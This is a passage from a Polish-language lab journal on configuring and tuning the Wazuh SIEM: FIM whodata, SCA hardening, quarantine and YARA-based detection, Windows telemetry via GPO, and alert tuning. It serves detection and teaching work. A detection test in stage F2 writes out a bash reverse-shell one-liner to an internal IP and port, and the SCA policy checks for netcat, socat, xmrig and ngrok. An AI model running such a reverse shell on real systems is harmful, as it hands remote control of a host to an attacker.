modułem:** to tryb FIM (Syscheck), który podpina się pod **kernel audit** (przez netlink,
na żywo — **nie czyta** pliku `audit.log`) i dokleja „kto/jakim procesem" do zmiany pliku.
Agent sam zakłada pod to reguły audytu z kluczem `wazuh_fim`.

> **Dlaczego nasz `wazuh.rules` pomija `/etc/sudoers.d`:** whodata i tak zakłada tam watch
> `wazuh_fim`. Dwa watche na jedną ścieżkę gryzą się (zdarzenie dostaje jeden klucz,
> whodata „milknie"). Dlatego audyt i whodata mają **rozłączne** ścieżki.

**Test** (na artexie):
```bash
echo '# lab-test audyt D' | sudo tee /etc/sudoers.d/lab-test        # added
echo '# druga linia zmiany' | sudo tee -a /etc/sudoers.d/lab-test   # modified (+diff)
sudo rm /etc/sudoers.d/lab-test                                     # deleted
```

**Wynik:** 3 zdarzenia na `/etc/sudoers.d/lab-test` od agenta `artex`, każde jako nasza
reguła **100130 (poziom 12)** „Zmiana uprawnień sudo", tryb **`realtime`** (nie `scheduled`!),
z `syscheck.audit.effective_user.name` (**kto**), `syscheck.audit.process.name` (**czym**,
`tee`) i `syscheck.diff` (**co** — dodane linie). To różnica S4 vs zwykły FIM: od „plik się
zmienił" do „**grzegorz** zmienił sudo **teraz**, przez `tee`".

![Ćw.D — FIM realtime + whodata: reguła 100130, poziom 12, agent artex](./screeny/sesja4/cwD-fim-whodata-100130-L12.png)

### Etap E — SCA (Security Configuration Assessment): własna polityka + hardening

**SCA** to okresowy audyt konfiguracji hosta względem **polityki** (lista checków „ma być
tak"). Nie wykrywa ataków — ocenia **hardening** (% zgodności). Cel E: wynik „przed",
hardening, wynik „po".

**E0 — brak skanu (brama wersji).** Panel SCA dla artexa: „No scans available". Log:
```
sca: Loaded policy 'cis_ubuntu22-04.yml'
sca: Skipping policy 'cis_ubuntu22-04.yml': 'Check Ubuntu version.'
sca: scan finished. Duration: 0 seconds.
```
> **Nauka:** wbudowane polityki CIS mają **bramę wersji OS**. Artex to Ubuntu **26.04**,
> a w zestawie 4.14.11 jest tylko `cis_ubuntu22-04` → pomijana. Dla nowej wersji trzeba
> **własnej polityki** bez tej bramy.

**E2 — wdrożenie własnej polityki `lab_linux_baseline.yml`** (6 checków: SSH root login,
SSH hasło, brak netcat/socat, auditd działa, prawa `/etc/shadow`, brak xmrig/ngrok).
Polityka to **plik grupy** + wpis w `agent.conf`. Na managerze:
```bash
sudo cp /root/materialy-4/manager/sca/lab_linux_baseline.yml /var/ossec/etc/shared/linux-ext/
sudo sed -i 's/Ubuntu 24\.04/Ubuntu 26.04/g' /var/ossec/etc/shared/linux-ext/lab_linux_baseline.yml   # brama 24→26
sudo chown wazuh:wazuh /var/ossec/etc/shared/linux-ext/lab_linux_baseline.yml
# blok <sca><policy>etc/shared/lab_linux_baseline.yml</policy> doklejony do linux-ext/agent.conf
sudo /var/ossec/bin/verify-agent-conf   # OK (WARNING "not found" nieszkodliwy: na agencie plik ląduje płasko z merged.mg)
```

> **Pułapka 1 — polityka też była przypięta do 24.04.** Paczkowa polityka ma
> `requirements: f:/etc/os-release -> r:Ubuntu 24.04`. Bez zmiany na `26.04` byłaby
> pomijana tak samo jak wbudowany CIS. Zmieniliśmy `sed`-em.

> **Pułapka 2 — checki komendowe ignorowane.** Log: `Ignoring check ... 'sca.remote_commands'
> is disabled`. Checki `c:` (uruchom komendę: `sshd -T`, `systemctl`, `stat`) są **domyślnie
> wyłączone** — bo inaczej przejęty manager mógłby wypchnąć politykę wykonującą dowolne
> komendy na agentach. Fix **lokalnie na agencie** (to świadoma decyzja zaufania, celowo
> nie da się jej włączyć zdalnie z managera):
> ```bash
> echo "sca.remote_commands=1" | sudo tee -a /var/ossec/etc/local_internal_options.conf
> sudo systemctl restart wazuh-agent
> ```

**Wynik „przed hardeningiem": 50%** (3/6). Zielone: auditd (90003 — postawiony w C),
`/etc/shadow` (90004), brak koparki (90005). Czerwone: SSH root login (90000), SSH hasło
(90001), netcat obecny (90002).

![Ćw.E — SCA 50% przed hardeningiem (3 passed, 3 failed)](./screeny/sesja4/cwE-sca-50-przed-hardeningiem.png)

**E3 — hardening** (użyliśmy pola `remediation` z checków FAILED). Na artexie:
```bash
printf 'PermitRootLogin no\nPasswordAuthentication no\n' | sudo tee /etc/ssh/sshd_config.d/00-hardening.conf
sudo apt purge -y netcat-openbsd netcat-traditional ncat socat; sudo rm -f /usr/bin/nc
sudo sshd -t && sudo systemctl restart ssh && sudo systemctl restart wazuh-agent
```
Po ponownym skanie: **83%** (90000 i 90002 zielone, 90001 wciąż czerwony).

> **Pułapka 3 — drop-in cloud-init.** Check 90001 sprawdza DWIE rzeczy: efektywne
> `passwordauthentication no` **oraz** że żaden drop-in nie mówi `yes`. Ubuntu zostawia
> `/etc/ssh/sshd_config.d/50-cloud-init.conf` z `PasswordAuthentication yes` — nasz
> `00-hardening.conf` wygrywa efektywnie, ale check wyłapuje zalegający plik jako ryzyko.
> Fix: zakomentować wpis w cloud-init:
> ```bash
> sudo sed -i 's/^PasswordAuthentication yes/#PasswordAuthentication yes (hardening)/' /etc/ssh/sshd_config.d/50-cloud-init.conf
> sudo sshd -t && sudo systemctl restart ssh && sudo systemctl restart wazuh-agent
> ```

**Wynik „po hardeningu": 100%** (6/6). Pełny cykl E: **50% → 83% → 100%**.

![Ćw.E — SCA 100% po hardeningu (6/6)](./screeny/sesja4/cwE-sca-100-po-hardeningu.png)

### Tuning (szum → cisza, bez utraty wykrywania)

Dwa realne przypadki fałszywych alarmów — wzorzec taki sam jak w Sesji 3: **obniż/wyklucz
to, co benigne i powtarzalne, ale zostaw wykrywanie prawdziwego zagrożenia.**

**1. `sdbinst.exe` (Windows) — zalewał telefon (ntfy).** Reguła wbudowana `92058`
„Application Compatibility Database launched" (poziom 12, MITRE T1546.011 Application
Shimming) odpalała się **co godzinę** z zaplanowanego zadania Windows (lab-win :23, DC01 :29)
— ~48 powiadomień/dobę. Fix: reguła `100720` w `local_rules.xml` obniża poziom **tylko**
dla `sdbinst` z zaufanego `System32`:
```xml
<rule id="100720" level="2">
  <if_sid>92058</if_sid>
  <field name="win.eventdata.image" type="pcre2">(?i)\\System32\\sdbinst\.exe$</field>
  <description>Application Compatibility DB (sdbinst z System32, zaplanowane) - wyciszone [lab]</description>
</rule>
```
`sdbinst` z **innej** ścieżki (typowy trop ataku) dalej daje poziom 12.

> **Pułapka — nazwa pola bez prefiksu `data.`** (jak w Sesji 3): w **regule** pole to
> `win.eventdata.image`, choć w indeksie/`jq`/DQL jest `data.win.eventdata.image`.

**2. Churn `runc` w `/tmp` (Linux) — 5 800 zdarzeń FIM.** Silnik kontenerów (`runc`)
kopiuje się do `/tmp/runc-processNNNN` i od razu kasuje — przy każdym starcie kontenera.
Nasz realtime FIM na `/tmp` + reguła `100301` (skan YARA na każdym nowym pliku) łapał
**każdy** z nich → zalew alertów + tysiące zbędnych skanów YARA (plik znika, zanim YARA
go przeskanuje).

![Tuning — zanim: 5 800 zdarzeń FIM z churnu runc w /tmp](./screeny/sesja4/tuning-runc-flood-5800.png)

Fix: wykluczenie w profilu `linux-ext` (`agent.conf`), **wewnątrz** `<syscheck>`, obok
istniejących `<ignore>`:
```xml
<ignore type="sregex">^/tmp/runc-process</ignore>
```
Reszta `/tmp` dalej monitorowana (malware w `/tmp/zlosliwy.sh` → nadal łapany). Walidacja
profilu: `sudo /var/ossec/bin/verify-agent-conf` (**OK**), restart agenta → churn ustał
(ostatnie `runc-process` o 08:53 UTC, potem cisza).

> **Pułapka — czas UTC vs lokalny.** `alerts.json` zapisuje czas w **UTC**, a dashboard
> pokazuje **lokalny** (UTC+1). 08:53 UTC = 09:53 lokalnie — łatwo się pomylić przy
> weryfikacji „czy nowe zdarzenia jeszcze lecą".

### Etap F — IT hygiene: wykrycie → reakcja (dwa scenariusze)

Pełny cykl reakcji na nieautoryzowane narzędzie. Wszystko (skrypty AR, YARA, reguły)
wgraliśmy w etapie A/C — tu tylko wyzwalamy. Dwa niezależne mechanizmy:

**F1 — kwarantanna po NAZWIE** (reguła 100110 → AR `kwarantanna`). Symulacja: atakujący
wrzuca koparkę do `/tmp`:
```bash
echo "udaje koparke" | sudo tee /tmp/xmrig
```
Reakcja (automatyczna, sekundy): FIM realtime (554) → reguła **100110** (nazwa pasuje do
listy CDB) → AR `kwarantanna` → zabicie procesu, SHA-256, przeniesienie do
`/var/ossec/kwarantanna/`, `chmod 000`. Weryfikacja — plik **zniknął z `/tmp`**, w kwarantannie
para plików:
```
20261229-100934_efecf299c5f5_xmrig        # izolowany plik, prawa ---------- (000)
20261229-100934_efecf299c5f5_xmrig.json   # metryczka: oryginal, sha256, uid/gid, regula, czas
```
`active-responses.log`: `kwarantanna: przeniesiono /tmp/xmrig ... regula=100110`. Alerty:
**100110** (L12) + **100140** (L8). Wycofanie **ręczne** (z `.json`) — celowo, nie automatyczne.

**F2 — skan YARA po TREŚCI** (reguła 100301 → AR `yara.sh` → 108001). Symulacja: skrypt
z reverse shellem (nazwa benigna, więc nie kwarantanna — tylko skan treści):
```bash
echo 'bash -i >& /dev/tcp/192.168.16.129/4444 0>&1' > /tmp/notatka.sh
```
Reakcja: FIM (554) → reguła **100301** → AR `yara.sh` skanuje → trafia regułę
**`Lab_Reverse_Shell`** → `active-responses.log`: `wazuh-yara: INFO - Scan result:
Lab_Reverse_Shell /tmp/notatka.sh` → dekoder → alert **108001** (L12). Widoczne w panelu
**Threat Intelligence → Malware Detection** (kolumna „Latest yara scanned files").

![Ćw.F — YARA w panelu Malware Detection (/tmp/notatka.sh = Lab_Reverse_Shell)](./screeny/sesja4/cwF-yara-malware-detection-panel.png)

> **Dwie drogi, dwa kryteria:** F1 łapie po **nazwie** (szybkie, lista CDB) i od razu
> **izoluje**; F2 łapie po **treści** (YARA, nawet gdy nazwa niewinna) i **alarmuje**.
> Razem = namiastka antywirusa złożona z Wazucha (FIM + AR + YARA).

> **Pułapka — `sudo cat kwarantanna/*.json` nie czyta.** Katalog kwarantanny ma prawa 700
> roota; `*` rozwija powłoka (jako user) **przed** `sudo` → nie widzi plików. Fix: pełna
> ścieżka albo `sudo bash -c 'cat .../*.json'` (gwiazdka rozwijana jako root).

Sprzątanie testów: `sudo rm -f /tmp/notatka.sh`; plik w kwarantannie zostaje (dowód).

### Etap B — Windows: telemetria wdrożona przez AD / Group Policy

Windowsowy odpowiednik etapów C/D (tam `auditd` na Linuksie — tu **Sysmon** na Windows).
**Adaptacja labu:** materiały zakładały konfigurację per maszyna; my wdrożyliśmy telemetrię
**centralnie przez GPO** z kontrolera domeny, bo `lab-win11` jest przyłączony do domeny.

> *Nazwy zgeneralizowane na potrzeby publicznego repo:* domena `lab.example.local`
> (`DC=lab,DC=example,DC=local`), komputer Windows 11 = `lab-win11` (nazwa AD inna niż etykieta
> agenta Wazuh), kontroler = `DC01`, identyfikator GPO = `{GPO-GUID}`.

**Architektura grup** (profile już były w paczce, przypisaliśmy agentów):
- grupa **`windows`** (bazowy): kanał Microsoft Defender,
- grupa **`windows-ext`** (rozszerzony): Sysmon, PowerShell 4103/4104, TaskScheduler, FIM
  (`C:\Lab\Dane` whodata) + rejestr (klucze Run/RunOnce, `HKLM\Software\Lab`).

**B1 — przypisanie agentów** (na managerze): oba Windowsy (`lab-win` 002, `DC01` 003) do grup
`windows` i `windows-ext`:
```bash
/var/ossec/bin/agent_groups -a -i 002 -g windows-ext -q
/var/ossec/bin/agent_groups -a -i 003 -g windows -q
/var/ossec/bin/agent_groups -a -i 003 -g windows-ext -q
```

**B2 — GPO „Lab - Telemetria Windows"** (na `DC01`), podpięte do korzenia domeny (bo `lab-win11`
siedzi w `CN=Computers`, a do kontenera nie da się linkować GPO; link w korzeniu obejmuje
oba komputery):
```powershell
New-GPO -Name 'Lab - Telemetria Windows'
New-GPLink -Name 'Lab - Telemetria Windows' -Target 'DC=lab,DC=example,DC=local'
```
*Ustawienia natywne (rejestr polityki, `Set-GPRegistryValue`):*
```powershell
# Script Block Logging (4104), Module Logging (4103), linia polecen w 4688
Set-GPRegistryValue -Name 'Lab - Telemetria Windows' -Key 'HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging' -ValueName EnableScriptBlockLogging -Type DWord -Value 1
Set-GPRegistryValue -Name 'Lab - Telemetria Windows' -Key 'HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\Audit' -ValueName ProcessCreationIncludeCmdLine_Enabled -Type DWord -Value 1
```
*Sysmon + polityka audytu + obiekty FIM — przez **skrypt startowy** `install-telemetria.ps1`
w SYSVOL* (GPO nie instaluje programów, więc Sysmon idzie skryptem startowym uruchamianym
jako SYSTEM przy starcie): instaluje Sysmona (config SwiftOnSecurity), ustawia podkategorie
audytu przez `auditpol` (GUID-y — działają na polskim Windows: Process Creation 4688, User
Account Mgmt 4720, Logon 4624/4625, Security System Extension 4697, …), tworzy `C:\Lab\Dane`
i klucz `HKLM\Software\Lab`, restartuje agenta.

Zastosowanie: `gpupdate /force` + **restart** maszyny (skrypty startowe odpalają się przy
starcie). Po restarcie na JOWISZ i DC01: `Sysmon64: Running` + świeże zdarzenia + audyt
„Tworzenie procesu: Success".

![Ćw.B — GPO podpięte do domeny](./screeny/sesja4/cwB-gpo-podpiete-do-domeny.png)
![Ćw.B — 4104 przez GPO na JOWISZ](./screeny/sesja4/cwB-4104-przez-gpo-jowisz.png)
![Ćw.B — skrypt startowy w GPO](./screeny/sesja4/cwB-skrypt-startowy-w-gpo.png)
![Ćw.B — Sysmon Running na JOWISZ](./screeny/sesja4/cwB-sysmon-running-jowisz.png)
![Ćw.B — Sysmon na DC01 po restarcie](./screeny/sesja4/cwB-sysmon-dc01-po-restarcie.png)

**B3 — testy → alerty w Wazuhu** (na JOWISZ wygenerowane, potwierdzone w `alerts.json`):

| Test | Technika | Alert Wazuh |
|---|---|---|
| `powershell -e <base64>` | zakodowane polecenie (fileless) | **92057** base64 encoded command |
| `net user lab-test /add` | konto lokalne (persystencja) | **60109** user account created (+ 92039 net.exe) |
| wpis w `HKLM\...\Run` | autostart (persystencja) | **594 / 750** registry checksum changed |
| plik EICAR | test antywirusa | **62124** Defender performed an action |
| kopia `.exe` do Temp | drop malware | **92213** executable in malware folder |

> **Pułapki etapu B:**
> 1. **Etykieta agenta ≠ nazwa AD** — agent „lab-win" to w AD komputer `JOWISZ` (nazwę ustawia
>    `WAZUH_AGENT_NAME`). GPO działa na nazwę AD.
> 2. **Nie da się linkować GPO do `CN=Computers`** (to kontener, nie OU) — linkujemy do korzenia
>    domeny albo do OU.
> 3. **Plik skryptu musi leżeć w folderze GPO** (`...\Machine\Scripts\Startup\`) — dodanie samego
>    *wpisu* na listę nie tworzy pliku (`-File ... does not exist`).
> 4. **`gpupdate /force` ≠ restart** — skrypty startowe uruchamiają się tylko przy **starcie**
>    systemu; `gpupdate` jedynie pobiera GPO.

> **Sysmon (Windows) ↔ auditd (Linux):** oba wpinają się w jądro i dają szczegółową telemetrię
> (procesy z linią poleceń, dostęp do plików). Zrobiliśmy obie strony: `auditd` w etapie C,
> Sysmon tutaj. Na Linuksie whodata (FIM) korzysta z tego samego podsystemu audytu.

### Etap G — tuning: metodyka pomiar → zmiana → pomiar

Tuning to nie „wyłącz regułę", tylko **dyscyplina**: zmierz szum, zmień celnie (obniż wagę, nie
usuwaj), zmierz ponownie — aż liczby potwierdzą skutek i bez utraty wykrywania.

**Pomiar szumu** (baseline) — które reguły lecą najczęściej:
```bash
sudo tail -n 20000 /var/ossec/logs/alerts/alerts.json \
  | jq -r '"\(.rule.id)\tL\(.rule.level)\t\(.rule.description)"' \
  | sort | uniq -c | sort -rn | head -20
```
Po włączeniu telemetrii Windows (etap B) czołówkę zajęła świeża telemetria — nr 1:
**60137 „Windows User Logoff"** (2223×, L3) — czysty szum operacyjny, zero wartości detekcyjnej.

**Worked example — wyciszenie 60137 w trzech iteracjach** (każda błędna próba złapana pomiarem):

| Próba | Zmiana | Pomiar po | Wniosek |
|---|---|---|---|
| baseline | — | 60137 = 2223 (L3) | najgłośniejsza |
| 1 | reguła-dziecko, goły `<if_sid>60137</if_sid>` | dalej L3 (226) | **nie złapała** — brak warunku dopasowania |
| 2 | `overwrite="yes"` na 60137 | dalej L3 (52) | **zignorowane** — `overwrite` zależy od kolejności ładowania reguł |
| 3 | dziecko **100730 + `<field>`** (L2) | 0 nowych (ost. 12:04:27) | ✅ **działa** |

Reguła, która zadziałała (`local_rules.xml`, grupa tuning):
```xml
  <rule id="100730" level="2">
    <if_sid>60137</if_sid>
    <field name="win.system.eventID">^538$|^551$|^4634$|^4647$</field>
    <description>Windows User Logoff - wyciszone (szum operacyjny)</description>
    <options>no_full_log</options>
  </rule>
```
Zastosowanie: `sudo /var/ossec/bin/wazuh-analysisd -t && sudo systemctl restart wazuh-manager`.

**Jak to działa:** reguła-dziecko (`if_sid` wskazuje 60137) z warunkiem `field` przejmuje
zdarzenie i nadaje mu **L2**. Wazuh loguje do alertów tylko **poziom ≥ 3**, więc logoff znika
z `alerts.json`/dashboardu/powiadomień — ale reguła dalej istnieje (można podnieść z powrotem).
Logon **60106 pozostaje** (155×) → wycięliśmy tylko szum, nie detekcję.

> **Lekcje G:**
> 1. **„Wpisałem `level=2`" ≠ „level jest 2"** — tylko pomiar po zmianie mówi, czy weszła
>    (dwie pierwsze próby „wyglądały" dobrze, a nie działały).
> 2. **Goły `<if_sid>` bez warunku** potrafi nie chwytać — dodaj `<field>`/`<match>`.
> 3. **`overwrite="yes"`** działa tylko, gdy reguły lokalne ładują się *po* wbudowanych; wzorzec
>    dziecka jest pewniejszy do obniżania wagi.
> 4. **Obniż poziom, nie usuwaj reguły** — zachowujesz możliwość powrotu i ścieżkę audytu.

**Wcześniejsze tuningi tą samą metodą** (udokumentowane wyżej): `sdbinst` (100720 — dziecko
92058 z `field`, L2) i churn `runc` w `/tmp` (wykluczenie w FIM). Każdy: zmierz → zmień → zmierz.

---

## Formularze

Wypełniane osobno: [docs/Wazuh-Formularz.md](./Wazuh-Formularz.md) (3.1–3.6).

---

## Notatki i pułapki

> Zapisujemy tu rzeczy, które nas zaskoczyły — to najcenniejsza część dziennika.

- **Sieć (02.12.2026):** serwer był `Bridged` i trzymał adres z domowej sieci
  192.168.100.0/24. Gdy host przeszedł na inną sieć (brama 172.16.128.1), stał się
  nieosiągalny — ani ping, ani SSH. W VMware istniały tylko VMnet1 (host-only) i
  VMnet8 (NAT); sieci 192.168.100.0 nie było. Naprawa: karta serwera → **NAT**,
  **pełny power off/on** (sam `reboot` nie przepina karty), nowy adres
  `192.168.180.142`. Wniosek: labowe VM trzymamy na NAT, nie na Bridged.
- **SSH:** usługa nie była zainstalowana; `sudo apt install -y openssh-server` +
  `systemctl enable --now ssh`. Logowanie kluczem ed25519 z Windowsa.
- **Reinstalacja od zera (02.12.2026):** serwer postawiony na nowo, by domknąć
  wszystkie kroki ćwiczenia. Tym razem **backup archiwum zrobiony poprawnie** —
  kopia `wazuh-install-files.tar` (z `root-ca.key`) w `backup\` na hoście
  **przed** `shred` na serwerze. Następnie: wyłączone repo, usunięty log
  instalacji i skrypt. Pełny runbook: [Wazuh-Instrukcja.md](./Wazuh-Instrukcja.md).
- **Rotacja haseł (02.12.2026):** pełna rotacja `wazuh-passwords-tool.sh -a -A -au
  wazuh-wui -ap …` — tym razem przeszła (kluczowe: flaga `-A` obok `-a` i
  użytkownik API `wazuh-wui`, nie `admin`). Zweryfikowane: `_cluster/health`
  `green` nowym hasłem admina, `filebeat test output` OK. Przedtem trzeba było
  dołożyć RAM — na 3,9 GB maszyna swapowała i łapała soft lockupy.
- **SAN certów = 127.0.0.1 (03.12.2026):** instalacja all-in-one (`-a`) generuje
  certy TLS tylko dla `localhost/127.0.0.1`. Wejście na dashboard po IP
  (`192.168.180.142`) daje ostrzeżenie przeglądarki (SAN nie pasuje). Komunikacji
  agent↔serwer (1514, `client.keys`) to **nie dotyczy** — dotyczy tylko HTTPS
  dashboardu/indexera. Naprawa docelowa: regen certów z IP/nazwą w `config.yml`.
- **NTP na lab-win (03.12.2026):** `w32tm /query /status` → `0x80070426` (usługa
  W32Time nie działała — na maszynie spoza domeny bywa „trigger-started"). Zegar był
  poprawny dzięki VMware Tools, ale NTP przez Windows stał. Naprawa:
  `Start-Service w32time; w32tm /resync` (źródło `time.windows.com`, stratum 5).
  Trwałość: `Set-Service w32time -StartupType Automatic`.

**Sesja 1 ukończona (03.12.2026):** wszystkie kroki (instalacja → backup → rotacja
→ weryfikacja → R → F → L → W → K → T → E) i checklista 3.5 domknięte. Formularze
3.1–3.5 wypełnione.

---

## Procedury

### Czyszczenie agenta Wazuh na Windows (bez śladu)

Pełne usunięcie agenta, tak by nowa rejestracja nie kolidowała ze starą.
Uruchamiać w maszynie Windows, PowerShell **jako Administrator**.

1. Co jest zainstalowane:
   ```powershell
   Get-Package -Name "*Wazuh*"
   ```
2. Deinstalacja po nazwie (pewniejsza niż `msiexec /x plik.msi` — nie wymaga
   znajomości pliku ani wersji):
   ```powershell
   Get-Package -Name "*Wazuh*" | Uninstall-Package -Force
   ```
3. Usunięcie resztek — folder zostaje po deinstalacji i trzyma `client.keys`
   (stary klucz rejestracji), który robi „ślad" przy ponownym enrollment:
   ```powershell
   Remove-Item "C:\Program Files (x86)\ossec-agent" -Recurse -Force
   ```
4. Weryfikacja (usługa nic nie zwraca, `Test-Path` daje `False`):
   ```powershell
   Get-Service -Name "Wazuh*" -ErrorAction SilentlyContinue; Test-Path "C:\Program Files (x86)\ossec-agent"
   ```

**Pułapka:** `msiexec /x wazuh-agent-4.14.11-1.msi /qn` nie odinstalowało agenta.
Przy `/qn` msiexec nie zgłasza błędu, a bez właściwego pliku MSI w bieżącym
katalogu po prostu nic nie robi. Zadziałała deinstalacja przez `Get-Package`.
